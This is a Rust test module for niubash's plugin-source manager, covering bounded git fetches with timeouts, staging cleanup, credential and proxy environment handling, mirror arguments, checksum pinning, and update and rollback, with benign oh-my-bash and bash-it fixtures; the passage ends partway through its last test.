use super::*;
use crate::test_support::PROCESS_STATE_LOCK;

struct EnvVarGuard {
    name: &'static str,
    previous: Option<std::ffi::OsString>,
}

impl EnvVarGuard {
    fn set(name: &'static str, value: &Path) -> Self {
        let previous = std::env::var_os(name);
        std::env::set_var(name, value);
        Self { name, previous }
    }

    fn set_os(name: &'static str, value: &std::ffi::OsStr) -> Self {
        let previous = std::env::var_os(name);
        std::env::set_var(name, value);
        Self { name, previous }
    }

    fn remove(name: &'static str) -> Self {
        let previous = std::env::var_os(name);
        std::env::remove_var(name);
        Self { name, previous }
    }
}

impl Drop for EnvVarGuard {
    fn drop(&mut self) {
        match &self.previous {
            Some(value) => std::env::set_var(self.name, value),
            None => std::env::remove_var(self.name),
        }
    }
}

fn unique_temp_dir(label: &str) -> PathBuf {
    let dir = std::env::temp_dir().join(format!(
        "niu-sources-{}-{}-{}",
        label,
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    fs::create_dir_all(&dir).unwrap();
    dir
}

/// A Command that sleeps well past any test budget (bounded-runner
/// tests kill it).
fn sleeping_command() -> Command {
    if cfg!(windows) {
        // Spawn ping directly rather than through `cmd /c`: cmd
        // resolves `ping` through its own PATH lookup, so a
        // PATH-less moment in the test process would end the
        // "hung" child instantly and the budget assertion would
        // exercise nothing. CreateProcess resolves a bare
        // ping.exe from System32 without consulting PATH.
        let mut command = Command::new("ping");
        command
            .args(["-n", "30", "127.0.0.1"])
            .stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null());
        command
    } else {
        let mut command = Command::new("sleep");
        command.arg("30");
        command
    }
}

/// The bounded git runner kills a hung child at the deadline and says
/// so, naming the origin (the slowsource P0 bounded the startup fetch;
/// niubash#293 extends the bound to the explicit verbs — the error must
/// say WHICH source hung).
#[test]
fn run_git_bounded_kills_a_hung_child_at_the_deadline() {
    let start = Instant::now();
    let err = run_git_bounded(
        sleeping_command(),
        FetchLimits {
            deadline: Some(Instant::now() + Duration::from_millis(250)),
            budget: Some(Duration::from_secs(120)),
            credential_guard: false,
        },
        "clone",
        "https://blackhole.example/repo.git",
    )
    .expect_err("a killed child must fail the run");
    let message = err.to_string();
    assert!(message.contains("timed out"), "{message}");
    assert!(
        message.contains("https://blackhole.example/repo.git"),
        "the timeout must name the origin: {message}"
    );
    assert!(
        message.contains("120"),
        "the budget is in the message: {message}"
    );
    assert!(
        start.elapsed() < Duration::from_secs(5),
        "the kill must land at the deadline, took {:?}",
        start.elapsed()
    );
}

/// Without a deadline the same runner behaves like the old `status()`:
/// success passes, a non-zero exit reports the status (and names the
/// origin, so a multi-source report is attributable).
#[test]
fn run_git_bounded_unbudgeted_propagates_exit_status() {
    // A fixed, non-zero status: `false` exits 1 on Unix, not 3, so drive
    // the status through the host shell instead of assuming its value.
    let mut ok = Command::new(if cfg!(windows) { "cmd" } else { "sh" });
    if cfg!(windows) {
        ok.args(["/c", "exit", "0"]);
    } else {
        ok.args(["-c", "exit 0"]);
    }
    run_git_bounded(
        ok,
        FetchLimits::default(),
        "init",
        "https://exit-code.example/ok.git",
    )
    .expect("exit 0 must pass");

    let mut bad = Command::new(if cfg!(windows) { "cmd" } else { "sh" });
    if cfg!(windows) {
        bad.args(["/c", "exit", "3"]);
    } else {
        bad.args(["-c", "exit 3"]);
    }
    let err = run_git_bounded(
        bad,
        FetchLimits::default(),
        "fetch",
        "https://exit-code.example/bad.git",
    )
    .expect_err("exit 3 must fail");
    assert!(err.to_string().contains("status 3"), "{err}");
    assert!(err.to_string().contains("exit-code.example"), "{err}");
}

/// niubash#809 F1 matrix, leg 1 — a child TERMINATED with a fatal
/// NTSTATUS (the deterministic stand-in for the real-network mid-clone
/// disconnect that killed git hard mid-transfer) must fail through the
/// same unified path as a normal non-zero exit: an Err naming the
/// origin that says the child was terminated abnormally, with the raw
/// status in hex — never a silent pass, never a misleading
/// "status -1".
#[test]
#[cfg(windows)]
fn run_git_bounded_names_an_abnormally_terminated_child() {
    for code in [0xFFFF_FFFFu32, 0xC000_0005] {
        let holder = unique_temp_dir("f1-abnormal");
        let marker = holder.join("child-pid");
        // The child publishes its own PID, then sleeps well past the
        // test: the killer (this test) polls the marker and
        // TerminateProcess'es the child with the matrix code while
        // run_git_bounded is still polling it.
        let script = format!(
            "$PID | Set-Content -Path '{}' -NoNewline; Start-Sleep -Seconds 30",
            marker.display()
        );
        let mut command = Command::new("powershell");
        command
            .args(["-NoProfile", "-Command", &script])
            .stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null());
        let runner = std::thread::spawn(move || {
            run_git_bounded(
                command,
                FetchLimits::default(),
                "clone",
                "https://midstream-cut.example/repo.git",
            )
        });
        let pid = loop {
            if let Ok(text) = fs::read_to_string(&marker) {
                if let Ok(pid) = text.trim().parse::<u32>() {
                    break pid;
                }
            }
            assert!(
                !runner.is_finished(),
                "child exited before the killer ran; marker={:?}",
                fs::read_to_string(&marker)
            );
            std::thread::sleep(Duration::from_millis(20));
        };
        terminate_process(pid, code);
        let err = runner
            .join()
            .unwrap()
            .expect_err("a terminated child must fail");
        let message = err.to_string();
        assert!(
            message.contains("terminated abnormally"),
            "must name the abnormal termination: {message}"
        );
        assert!(
            message.contains(&format!("{code:#010x}")),
            "must carry the raw status {code:#010x}: {message}"
        );
        assert!(
            message.contains("midstream-cut.example"),
            "must name the origin: {message}"
        );
        let _ = fs::remove_dir_all(&holder);
    }
}

/// niubash#809 F1 matrix, leg 2 — a TerminateProcess kill with a
/// NORMAL small code is indistinguishable from an ordinary non-zero
/// exit and keeps the pinned "exited with status N" wording (the D1-D4
/// evidence text).
#[test]
#[cfg(windows)]
fn run_git_bounded_reports_a_small_code_kill_as_a_status() {
    let holder = unique_temp_dir("f1-smallcode");
    let marker = holder.join("child-pid");
    let script = format!(
        "$PID | Set-Content -Path '{}' -NoNewline; Start-Sleep -Seconds 30",
        marker.display()
    );
    let mut command = Command::new("powershell");
    command
        .args(["-NoProfile", "-Command", &script])
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null());
    let runner = std::thread::spawn(move || {
        run_git_bounded(
            command,
            FetchLimits::default(),
            "clone",
            "https://smallcode-cut.example/repo.git",
        )
    });
    let pid = loop {
        if let Ok(text) = fs::read_to_string(&marker) {
            if let Ok(pid) = text.trim().parse::<u32>() {
                break pid;
            }
        }
        assert!(!runner.is_finished(), "child exited before the killer ran");
        std::thread::sleep(Duration::from_millis(20));
    };
    terminate_process(pid, 128);
    let err = runner
        .join()
        .unwrap()
        .expect_err("a killed child must fail");
    let message = err.to_string();
    assert!(
        message.contains("exited with status 128"),
        "a small-code kill keeps the pinned wording: {message}"
    );
    assert!(!message.contains("abnormally"), "{message}");
    let _ = fs::remove_dir_all(&holder);
}

/// TerminateProcess a pid with a chosen exit code (the F1 matrix's
/// killer). Test-only.
#[cfg(windows)]
fn terminate_process(pid: u32, code: u32) {
    use windows_sys::Win32::Foundation::CloseHandle;
    use windows_sys::Win32::System::Threading::{OpenProcess, PROCESS_TERMINATE};
    unsafe {
        let handle = OpenProcess(PROCESS_TERMINATE, 0, pid);
        assert!(!handle.is_null(), "OpenProcess({pid}) failed");
        let _ = windows_sys::Win32::System::Threading::TerminateProcess(handle, code);
        let _ = CloseHandle(handle);
    }
}

/// niubash#809 F1 matrix, leg 3 — the shared fetch pipeline itself: a
/// failed clone (connection refused — the D1 shape) must return an
/// Err through the unified path AND leave no `.staging-*` directory
/// behind, exactly like the D1-D4 evidence.
#[test]
fn failed_fetch_cleans_its_staging_tree() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("f1-refused");
    let root = temp.join("sources");
    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);
    let _spec = EnvVarGuard::set("NIU_PLUGIN_SPEC", &temp.join("plugins.json"));
    let err = match fetch_source_to_staging(&SourceInstallRequest {
        origin: "https://127.0.0.1:1/nope.git".to_string(),
        ..SourceInstallRequest::default()
    }) {
        Err(err) => err,
        Ok(fetched) => panic!(
            "a refused origin must fail the fetch, got {:?}",
            fetched.staging
        ),
    };
    let message = err.to_string();
    assert!(
        message.contains("127.0.0.1:1") || message.contains("nope.git"),
        "the failure must name the origin: {message}"
    );
    let strays: Vec<String> = fs::read_dir(&root)
        .map(|entries| {
            entries
                .filter_map(|entry| entry.ok())
                .map(|entry| entry.file_name().to_string_lossy().into_owned())
                .filter(|name| name.starts_with(".staging-"))
                .collect()
        })
        .unwrap_or_default();
    assert!(strays.is_empty(), "staging trees left behind: {strays:?}");
    let _ = fs::remove_dir_all(&temp);
}

/// niubash#809 F1 matrix, leg 4 — the cleanup retry: a freshly killed
/// git tree can hold staging handles for a few milliseconds; the
/// removal must wait them out instead of silently giving up (the
/// historical `.staging-*` residue).
#[test]
#[cfg(windows)]
fn staging_cleanup_retries_past_a_lagging_handle() {
    use std::io::Write;
    use std::os::windows::fs::OpenOptionsExt;
    let holder = unique_temp_dir("f1-lag");
    let staging = holder.join(".staging-test");
    fs::create_dir_all(&staging).unwrap();
    let mut file = fs::File::create(staging.join("pack.txt")).unwrap();
    file.write_all(b"data").unwrap();
    drop(file);
    // Hold the file with NO sharing: remove_dir_all fails until the
    // handle closes (~300ms), which the retry loop must outlast.
    let held = std::fs::OpenOptions::new()
        .read(true)
        .share_mode(0)
        .open(staging.join("pack.txt"))
        .unwrap();
    let release_at = holder.join("release");
    let closer = std::thread::spawn(move || {
        std::thread::sleep(Duration::from_millis(300));
        drop(held);
        let _ = release_at;
    });
    remove_staging_with_retry(&staging).expect("the retry must outlast the handle lag");
    assert!(!staging.exists(), "the staging tree must be gone");
    closer.join().unwrap();
    // An already-missing tree is success (idempotent re-clean).
    remove_staging_with_retry(&staging).expect("a missing tree is Ok");
    let _ = fs::remove_dir_all(&holder);
}

/// The guards are plain env overrides on the spawned command —
/// assert them on the Command itself (no process needed).
#[test]
fn credential_guards_are_applied_to_the_command() {
    let mut command = Command::new("git");
    command
        .env("GIT_TERMINAL_PROMPT", "1")
        .env("GIT_ASKPASS", "gui-askpass");
    apply_credential_guards(&mut command);
    let env_of = |key: &str| {
        command
            .get_envs()
            .find(|(name, _)| *name == std::ffi::OsStr::new(key))
            .and_then(|(_, value)| value)
            .and_then(|value| value.to_str())
    };
    assert_eq!(env_of("GIT_TERMINAL_PROMPT"), Some("0"));
    assert_eq!(env_of("GIT_ASKPASS"), Some("echo"));
}

/// niubash#294: the proxy environment rides onto every spawned git
/// command — and an uppercase-only environment (the field shape: the
/// user exported `HTTPS_PROXY`, a wrapper layer dropped the lowercase
/// variant) yields a spelling curl inside git honors regardless of the
/// platform's case rules. Absent variables are never invented. (Env
/// names are case-insensitive on Windows, so the guards here clear by
/// one spelling and every command-env lookup ignores case.)
#[test]
fn proxy_environment_is_forwarded_and_case_mirrored() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    // Clear-then-set, declared so the reverse drop order restores the
    // original block exactly (a Windows remove is case-insensitive).
    let _clear_https_upper = EnvVarGuard::remove("HTTPS_PROXY");
    let _clear_https_lower = EnvVarGuard::remove("https_proxy");
    let _https = EnvVarGuard::set_os(
        "HTTPS_PROXY",
        std::ffi::OsStr::new("http://proxy.example:7890"),
    );
    let _clear_http_upper = EnvVarGuard::remove("HTTP_PROXY");
    let _clear_http_lower = EnvVarGuard::remove("http_proxy");
    let _clear_all_upper = EnvVarGuard::remove("ALL_PROXY");
    let _clear_all_lower = EnvVarGuard::remove("all_proxy");
    let _clear_no_upper = EnvVarGuard::remove("NO_PROXY");
    let _clear_no_lower = EnvVarGuard::remove("no_proxy");

    let mut command = Command::new("git");
    apply_proxy_passthrough(&mut command);
    // Case-insensitive on purpose: the child block carries ONE
    // https_proxy variable under some spelling — every lookup must
    // find the forwarded value.
    let value_for = |key: &str| {
        command
            .get_envs()
            .filter(|(name, _)| {
                name.to_str()
                    .is_some_and(|name| name.eq_ignore_ascii_case(key))
            })
            .find_map(|(_, value)| value)
            .and_then(|value| value.to_str())
    };
    assert_eq!(value_for("HTTPS_PROXY"), Some("http://proxy.example:7890"));
    assert_eq!(
        value_for("https_proxy"),
        Some("http://proxy.example:7890"),
        "a lowercase spelling must exist for curl's case-sensitive lookup"
    );
    assert_eq!(
        value_for("HTTP_PROXY"),
        None,
        "absent variables are not invented"
    );
    assert_eq!(value_for("ALL_PROXY"), None);
    assert_eq!(value_for("NO_PROXY"), None);
    assert_eq!(value_for("no_proxy"), None);
}

/// niubash#293: an explicit verb with no `fetch_budget` gets the verb
/// budget (`NIU_PLUGIN_FETCH_TIMEOUT_MS` here), so a blackholed origin
/// fails BOUNDED and the error names the origin — it used to hang the
/// verb until the user killed niu.
#[test]
fn verb_fetch_budget_bounds_an_explicit_fetch_by_default() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("verb-budget");
    let root = temp.join("sources");
    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);
    let _spec = EnvVarGuard::set("NIU_PLUGIN_SPEC", &temp.join("plugins.json"));
    // niubash#809 F4: remove republishes the generated loader — keep
    // it off the real ~/.niubash.
    let _loader = EnvVarGuard::set(
        "NIU_PLUGIN_LOADER_PATH",
        &temp.join("generated/plugins.niu"),
    );
    let _budget = EnvVarGuard::set_os("NIU_PLUGIN_FETCH_TIMEOUT_MS", std::ffi::OsStr::new("300"));

    let start = Instant::now();
    let err = install_or_adopt(SourceInstallRequest {
        // RFC 5737 TEST-NET-3: never routable, so the clone hangs in
        // the connect phase instead of failing fast.
        origin: "https://203.0.113.1/repo.git".to_string(),
        ..SourceInstallRequest::default()
    })
    .expect_err("a blackholed fetch must fail at the verb budget");
    assert!(
        start.elapsed() < Duration::from_secs(10),
        "the verb budget must bound the fetch, took {:?}",
        start.elapsed()
    );
    let message = err.to_string();
    assert!(message.contains("timed out"), "{message}");
    assert!(
        message.contains("203.0.113.1"),
        "the timeout must name the source: {message}"
    );
    // The killed fetch leaves no staging churn behind.
    let leftovers: Vec<String> = fs::read_dir(&root)
        .unwrap()
        .filter_map(Result::ok)
        .map(|entry| entry.file_name().to_string_lossy().into_owned())
        .collect();
    assert!(
        leftovers.iter().all(|name| name == "registry.json"),
        "no staging leftovers: {leftovers:?}"
    );

    let _ = fs::remove_dir_all(&temp);
}

fn write_omb_fixture(root: &Path, marker: &str) {
    fs::create_dir_all(root.join("themes/robbyrussell")).unwrap();
    fs::create_dir_all(root.join("themes/agnoster")).unwrap();
    fs::create_dir_all(root.join("plugins/git")).unwrap();
    fs::create_dir_all(root.join("aliases")).unwrap();
    fs::create_dir_all(root.join("completions")).unwrap();
    fs::write(
        root.join("oh-my-bash.sh"),
        "#!/usr/bin/env bash\ncase $- in *i*) ;; *) return;; esac\n\
         _omb_util_print() { printf '%s\\n' \"$*\"; }\n",
    )
    .unwrap();
    fs::write(
        root.join("themes/robbyrussell/robbyrussell.theme.sh"),
        format!("# marker={marker}\nPS1='➜ %~ '\n"),
    )
    .unwrap();
    fs::write(
        root.join("themes/agnoster/agnoster.theme.sh"),
        format!("# marker={marker}\nPS1='%(?)%~# '\n"),
    )
    .unwrap();
    fs::write(
        root.join("plugins/git/git.plugin.sh"),
        format!("# marker={marker}\nalias gg='git status'\n"),
    )
    .unwrap();
    fs::write(
        root.join("aliases/cargo.aliases.sh"),
        "alias cb='cargo build'\n",
    )
    .unwrap();
    fs::write(
        root.join("completions/git.completion.sh"),
        format!("# marker={marker}\n_omb_completion_git_stub() {{ :; }}\n"),
    )
    .unwrap();
}

/// Minimal bash-it-shaped fixture (corpus layout:
/// `D:/repo/rubash/target-ecosys/repos/bash-it`).
fn write_bash_it_fixture(root: &Path, marker: &str) {
    fs::create_dir_all(root.join("lib")).unwrap();
    fs::create_dir_all(root.join("aliases/available")).unwrap();
    fs::create_dir_all(root.join("plugins/available")).unwrap();
    fs::create_dir_all(root.join("completion/available")).unwrap();
    fs::create_dir_all(root.join("themes/demox")).unwrap();
    fs::write(
        root.join("bash_it.sh"),
        "#!/usr/bin/env bash\ncite() { :; }\nabout-plugin() { :; }\n\
         for _f in \"$BASH_IT/enabled\"/*.bash; do\n  [ -r \"$_f\" ] && . \"$_f\"\ndone\nunset _f\n",
    )
    .unwrap();
    fs::write(root.join("lib/composure.bash"), "# composure stub\n").unwrap();
    fs::write(
        root.join("aliases/available/apt.aliases.bash"),
        format!("# marker={marker}\nalias apts='apt search'\n"),
    )
    .unwrap();
    fs::write(
        root.join("plugins/available/base.plugin.bash"),
        "# BASH_IT_LOAD_PRIORITY: 350\n_about 'base helpers'\n_base_fn() { :; }\n",
    )
    .unwrap();
    fs::write(
        root.join("completion/available/docker.completion.bash"),
        "# docker completion stub\n",
    )
    .unwrap();
    fs::write(
        root.join("themes/demox/demox.theme.bash"),
        "PS1='demox> '\n",
    )
    .unwrap();
}

/// Minimal bash-completion-shaped fixture (corpus layout:
/// `D:/repo/rubash/target-ecosys/repos/bash-completion`).
fn write_bash_completion_fixture(root: &Path) {
    fs::create_dir_all(root.join("completions")).unwrap();
    fs::write(
        root.join("bash_completion"),
        "# bash_completion stub\nBASH_COMPLETION_STUB=1\n",
    )
    .unwrap();
    fs::write(root.join("completions/git.bash"), "# git completion stub\n").unwrap();
}

fn local_request(origin: &Path) -> SourceInstallRequest {
    SourceInstallRequest {
        adapter: None,
        origin: origin.to_string_lossy().into_owned(),
        ref_name: None,
        commit: None,
        expected_checksum: None,
        id: None,
        entry: None,
        fetch_budget: None,
        credential_guard: false,
    }
}

#[test]
fn oh_my_bash_adapter_detects_layout_and_enumerates_assets() {
    let temp = unique_temp_dir("adapter-detect");
    write_omb_fixture(&temp, "v1");
    let adapter = adapter_for("oh-my-bash").unwrap();
    assert!(adapter.detect(&temp));
    // A niubash bundle tree is not an oh-my-bash tree.
    let bundle = unique_temp_dir("adapter-detect-bundle");
    fs::write(bundle.join("bundle.toml"), "name = \"x\"\n").unwrap();
    assert!(!adapter.detect(&bundle));
    assert!(detect_source_adapter(&bundle).is_none());

    let assets = adapter.list_assets(&temp);
    let names: Vec<(String, String)> = assets
        .iter()
        .map(|a| (a.kind.as_str().to_string(), a.name.clone()))
        .collect();
    assert!(
        names.contains(&("theme".into(), "agnoster".into())),
        "{names:?}"
    );
    assert!(
        names.contains(&("theme".into(), "robbyrussell".into())),
        "{names:?}"
    );
    assert!(
        names.contains(&("plugin".into(), "git".into())),
        "{names:?}"
    );
    assert!(
        names.contains(&("alias".into(), "cargo".into())),
        "{names:?}"
    );
    let _ = fs::remove_dir_all(&temp);
    let _ = fs::remove_dir_all(&bundle);
}

#[test]
fn loader_snippet_is_guarded_and_sets_omb_channel() {
    let record = SourceRecord {
        id: "oh-my-bash".to_string(),
        adapter: "oh-my-bash".to_string(),
        url: "unused".to_string(),
        ref_name: LOCAL_ORIGIN_REF.to_string(),
        version: "unknown".to_string(),
        path: PathBuf::from("/unused/oh-my-bash"),
        license: "MIT".to_string(),
        installed_at: String::new(),
        commit_sha: None,
        previous: None,
        spec_enabled: None,
        spec_theme: None,
    };
    let snippet = adapter_for("oh-my-bash").unwrap().loader_snippet(&record);
    assert!(snippet.contains("if [ -f "), "{snippet}");
    assert!(snippet.contains("/oh-my-bash/oh-my-bash.sh"), "{snippet}");
    assert!(snippet.contains("export OSH"), "{snippet}");
    // Separator normalization keeps OMB's internal globs working when
    // NIU_PLUGIN_SOURCES_ROOT is in Windows form (the closed
    // `${var//\\//}` substitution, same form as the rc HOME bootstrap).
    assert!(snippet.contains(r"${OSH//\\//}"), "{snippet}");
    assert!(snippet.contains("export NIU_THEME_SOURCE=omb"), "{snippet}");
    assert!(snippet.contains(". \"$OSH/oh-my-bash.sh\""), "{snippet}");
    // The snippet must not force a theme default: plugins-only
    // activation keeps the niubash prompt, and theme picks come from
    // the managed block's OSH_THEME line.
    assert!(!snippet.contains("OSH_THEME"), "{snippet}");
    // The fallback note must be visible in the snippet.
    assert!(
        snippet.contains("fallback stays active when absent"),
        "{snippet}"
    );
}

#[test]
fn add_remove_round_trip_local_origin() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("add-round-trip");
    let origin = temp.join("origin");
    let root = temp.join("sources");
    write_omb_fixture(&origin, "v1");
    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);
    // Removal is spec-aware since 1.3.1 (an uninstall drops the
    // declaration); keep the test off the real ~/.niubash spec. The
    // removal also republishes the generated loader (niubash#809 F4)
    // — keep that off the real ~/.niubash too.
    let _spec = EnvVarGuard::set("NIU_PLUGIN_SPEC", &temp.join("plugins.json"));
    let _loader = EnvVarGuard::set(
        "NIU_PLUGIN_LOADER_PATH",
        &temp.join("generated/plugins.niu"),
    );

    let record = add_source(local_request(&origin)).expect("add must succeed");
    assert_eq!(record.id, "oh-my-bash");
    assert_eq!(record.license, "MIT");
    assert_eq!(record.ref_name, LOCAL_ORIGIN_REF);
    assert!(record.path.ends_with("oh-my-bash"));

    // niubash#647: no trust step — an installed source contributes its
    // theme entries immediately.
    let entries = source_theme_entries();
    let names: Vec<&str> = entries.iter().map(|e| e.name.as_str()).collect();
    assert!(names.contains(&"robbyrussell"), "{names:?}");
    assert!(names.contains(&"agnoster"), "{names:?}");

    let statuses = list_sources();
    assert_eq!(statuses.len(), 1);
    assert_eq!(statuses[0].state, "ready");
    assert_eq!(statuses[0].asset_count, Some(5));

    let removed = remove_source("oh-my-bash").expect("remove must succeed");
    assert!(!removed.exists());
    assert!(read_source_registry().is_empty());
    assert!(source_theme_entries().is_empty());

    let _ = fs::remove_dir_all(&temp);
}

/// §14.8 iron invariant, git side: a configured insteadOf mirror adds
/// `-c url.<mirror>.insteadOf=https://github.com/` to every clone /
/// fetch-by-sha invocation while the origin argument stays canonical
/// (the registry keeps GitHub URLs; the mirror is transport-only).
/// Exercised on the pure arg builder — the observable contract git
/// receives; `git_fetch_commit_to` splices the very same
/// `mirrors::git_clone_args(origin)` result into its subcommands.
#[test]
fn git_clone_args_carry_instead_of_mirror_for_github_origins_only() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("mirror-args");
    let config = temp.join("mirrors.json");
    fs::write(
        &config,
        concat!(
            "{ \"schema\": \"niubash:mirrors@0.1.0\", ",
            "\"active\": \"custom\", ",
            "\"github\": { \"git_instead_of\": \"https://git.example.com/github.com\" } }",
        ),
    )
    .unwrap();
    let _guard = EnvVarGuard::set("NIU_MIRRORS", &config);

    let origin = "https://github.com/ohmybash/oh-my-bash.git";
    let args = clone_arg_list(origin, "HEAD", false);
    let expected_pair = [
        "-c",
        "url.https://git.example.com/github.com.insteadOf=https://github.com/",
    ];
    assert!(
        args.windows(2).any(|window| window == expected_pair),
        "clone args missing insteadOf pair: {args:?}"
    );
    // The credential guard rides only the budgeted (startup) path, and
    // its `-c` keys must precede the subcommand (see `run_git_bounded`).
    let guarded = clone_arg_list(origin, "HEAD", true);
    let clone_at = guarded
        .iter()
        .position(|arg| arg == "clone")
        .expect("clone subcommand present");
    assert!(
        guarded[..clone_at]
            .windows(2)
            .any(|window| window == ["-c", "credential.helper="]),
        "guarded clone args missing credential.helper=: {guarded:?}"
    );
    assert!(
        !args.contains(&"credential.helper=".to_string()),
        "explicit verbs keep git's own prompting: {args:?}"
    );
    // The origin handed to `git clone` is still the canonical URL —
    // git does the rewrite, the recorded origin never changes.
    assert_eq!(args.last().map(String::as_str), Some(origin));
    assert!(args.contains(&"clone".to_string()));

    // Without a mirror config the args carry no insteadOf keys.
    let _guard = EnvVarGuard::set("NIU_MIRRORS", &temp.join("absent.toml"));
    let args = clone_arg_list(origin, "v1", false);
    assert!(
        !args.iter().any(|arg| arg.contains("insteadOf")),
        "unexpected insteadOf without a mirror: {args:?}"
    );
    assert!(args.contains(&"--branch".to_string()));
    assert!(args.contains(&"v1".to_string()));

    // Local (non-GitHub) origins never get mirror config.
    let _guard = EnvVarGuard::set("NIU_MIRRORS", &config);
    let args = clone_arg_list("D:/repo/local-origin", LOCAL_ORIGIN_REF, false);
    assert!(
        !args.iter().any(|arg| arg.contains("insteadOf")),
        "local origin must not be mirrored: {args:?}"
    );

    let _ = fs::remove_dir_all(&temp);
}

#[test]
fn add_rejects_checksum_mismatch_and_records_nothing() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("add-checksum");
    let origin = temp.join("origin");
    let root = temp.join("sources");
    write_omb_fixture(&origin, "v1");
    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);

    let request = SourceInstallRequest {
        expected_checksum: Some("deadbeef".to_string()),
        ..local_request(&origin)
    };
    let err = add_source(request).expect_err("mismatch must fail");
    assert!(err.to_string().contains("checksum mismatch"), "{err}");
    assert!(read_source_registry().is_empty());
    assert!(
        !root.join("oh-my-bash").exists(),
        "failed installs must not promote"
    );
    // No staging litter.
    let leftovers: Vec<_> = fs::read_dir(&root)
        .map(|entries| {
            entries
                .filter_map(Result::ok)
                .map(|e| e.file_name())
                .collect()
        })
        .unwrap_or_default();
    assert!(
        !leftovers
            .iter()
            .any(|n| n.to_string_lossy().starts_with(".staging-")),
        "staging must be removed on failure: {leftovers:?}"
    );
    let _ = fs::remove_dir_all(&temp);
}

/// A pinned checksum must gate the ADOPTION path too (wt83 #173): an
/// already-registered identity is only adopted when its recorded tree
/// checksum matches the pin — otherwise the pin would be silently
/// ignored exactly like the `plugin add` bug this closes.
#[test]
fn install_or_adopt_verifies_a_pinned_checksum_against_the_registered_tree() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("adopt-pin");
    let origin = temp.join("origin");
    let root = temp.join("sources");
    write_omb_fixture(&origin, "v1");
    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);
    let record = add_source(local_request(&origin)).unwrap();

    // The matching pin adopts without a fetch.
    let (adopted, was_adopted) = install_or_adopt(SourceInstallRequest {
        expected_checksum: Some(tree_pin_digest(&record).expect("tree digest")),
        ..local_request(&origin)
    })
    .expect("matching pin must adopt");
    assert!(was_adopted);
    assert_eq!(adopted.id, record.id);
    assert_eq!(read_source_registry().len(), 1);

    // A wrong pin is refused — nothing registered, nothing fetched.
    let err = install_or_adopt(SourceInstallRequest {
        expected_checksum: Some("deadbeef".to_string()),
        ..local_request(&origin)
    })
    .expect_err("wrong pin must be refused on adopt");
    assert!(err.to_string().contains("checksum mismatch"), "{err}");
    assert_eq!(read_source_registry().len(), 1);

    let _ = fs::remove_dir_all(&temp);
}

#[test]
fn update_records_previous_and_rollback_restores_git_origin() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("update-rollback-git");
    let repo = temp.join("omb-repo");
    let root = temp.join("sources");
    // Two refs in one local git remote: v1 (install), v2 (update).
    write_omb_fixture(&repo, "v1");
    let git = |args: &[&str]| {
        let status = Command::new("git")
            .arg("-C")
            .arg(&repo)
            .args(args)
            .status()
            .expect("git must be available");
        assert!(status.success(), "git {args:?} failed");
    };
    git(&["init", "-q"]);
    git(&["checkout", "-q", "-b", "v1"]);
    git(&["add", "-A"]);
    git(&[
        "-c",
        "user.email=t@example.com",
        "-c",
        "user.name=t",
        "commit",
        "-q",
        "-m",
        "v1",
    ]);
    git(&["checkout", "-q", "-b", "v2"]);
    write_omb_fixture(&repo, "v2");
    git(&["add", "-A"]);
    git(&[
        "-c",
        "user.email=t@example.com",
        "-c",
        "user.name=t",
        "commit",
        "-q",
        "-m",
        "v2",
    ]);

    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);
    let request = |git_ref: &str| SourceInstallRequest {
        adapter: None,
        origin: repo.to_string_lossy().into_owned(),
        ref_name: Some(git_ref.to_string()),
        commit: None,
        expected_checksum: None,
        id: None,
        entry: None,
        fetch_budget: None,
        credential_guard: false,
    };
    let v1 = add_source(request("v1")).expect("install from git ref v1");
    let theme_v1 =
        fs::read_to_string(v1.path.join("themes/robbyrussell/robbyrussell.theme.sh")).unwrap();
    assert!(theme_v1.contains("marker=v1"), "{theme_v1}");

    let summary = update_source("oh-my-bash", request("v2")).expect("update to v2");
    let previous = summary.previous.expect("previous recorded");
    assert_eq!(previous.ref_name, "v1");
    assert_eq!(previous.version, v1.version);
    let theme_now =
        fs::read_to_string(root.join("oh-my-bash/themes/robbyrussell/robbyrussell.theme.sh"))
            .unwrap();
    assert!(theme_now.contains("marker=v2"), "{theme_now}");

    let rolled = rollback_source("oh-my-bash").expect("rollback must succeed");
    assert_eq!(rolled.version, v1.version);
    assert!(read_source_registry()[0].previous.is_none());
    let theme_rolled =
        fs::read_to_string(root.join("oh-my-bash/themes/robbyrussell/robbyrussell.theme.sh"))
            .unwrap();
    assert!(theme_rolled.contains("marker=v1"), "{theme_rolled}");
    assert_eq!(list_sources()[0].state, "ready");
    let _ = fs::remove_dir_all(&temp);
}

#[test]
fn rollback_rebuilds_from_the_current_local_origin() {
    // niubash#647: rollback carries no integrity gate of its own — a
    // local-path origin is re-snapshotted as it stands NOW (the old
    // §12.4 checksum refusal was drift machinery and is gone). The
    // previous *ref* is what rollback restores; for a local origin the
    // ref names the live directory, so the rebuilt tree is the
    // origin's current content.
